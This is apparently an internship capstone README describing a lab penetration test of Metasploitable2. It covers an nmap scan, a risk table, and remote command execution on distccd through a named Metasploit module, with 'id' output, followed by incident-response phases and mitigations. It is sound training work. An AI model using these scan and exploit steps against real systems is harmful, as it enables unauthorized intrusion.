# Apexplanet-Task-5-Capstone-Project-Incident-Response
# Task 5 – Capstone Project & Incident Response

## Cybersecurity Internship

### Objective

The objective of this capstone project is to perform a complete vulnerability assessment on a vulnerable Linux machine (Metasploitable2), identify security weaknesses, demonstrate ethical exploitation in a controlled environment, and simulate an incident response process.

---

## Lab Environment

**Attacker Machine**

- Kali Linux
- IP Address: 192.168.56.101

**Target Machine**

- Metasploitable2
- IP Address: 192.168.56.102

**Network**

VirtualBox Host-Only Network

---

## Tools Used

- Kali Linux
- Nmap
- Metasploit Framework
- VirtualBox
- Linux Terminal

---

## Network Scan

Command:

```bash
nmap -sV -p 21,22,3632 192.168.56.102
```

Discovered Services

| Port | Service | Version |
|------|----------|----------|
|21|FTP|vsFTPd 2.3.4|
|22|SSH|OpenSSH 4.7p1|
|3632|DistCC|distccd v1|

---

## Vulnerability Assessment

### FTP (Port 21)

- Software: vsFTPd 2.3.4
- Risk: High

---

### SSH (Port 22)

- Software: OpenSSH 4.7p1
- Risk: Medium

---

### DistCC (Port 3632)

- Risk: Critical

The DistCC service was vulnerable to Remote Command Execution.

---

## Exploitation

Metasploit Module

```
exploit/unix/misc/distcc_exec
```

Payload

```
cmd/unix/generic
```

Command Executed

```
id
```

Output

```
uid=1(daemon)
gid=1(daemon)
groups=1(daemon)
```

This confirmed successful remote command execution.

---

## Incident Response

The following phases were simulated:

- Detection
- Analysis
- Containment
- Eradication
- Recovery
- Lessons Learned

---

## Risk Assessment

| Vulnerability | Risk |
|--------------|------|
|DistCC|Critical|
|vsFTPd|High|
|OpenSSH|Medium|

---

## Mitigation

- Disable unnecessary services
- Apply security patches
- Restrict network access
- Use strong authentication
- Enable continuous monitoring

---

## Project Files

- Task 5 Report
- Nmap Scan Results
- Incident Response Report
- Findings Report
- Network Diagram
- Screenshots

---

## Learning Outcomes

- Network Scanning
- Service Enumeration
- Vulnerability Assessment
- Ethical Exploitation
- Incident Response
- Risk Assessment
- Cybersecurity Documentation

---

## Author

**ANKALA VENKATA RAGHU**

Cybersecurity Internship
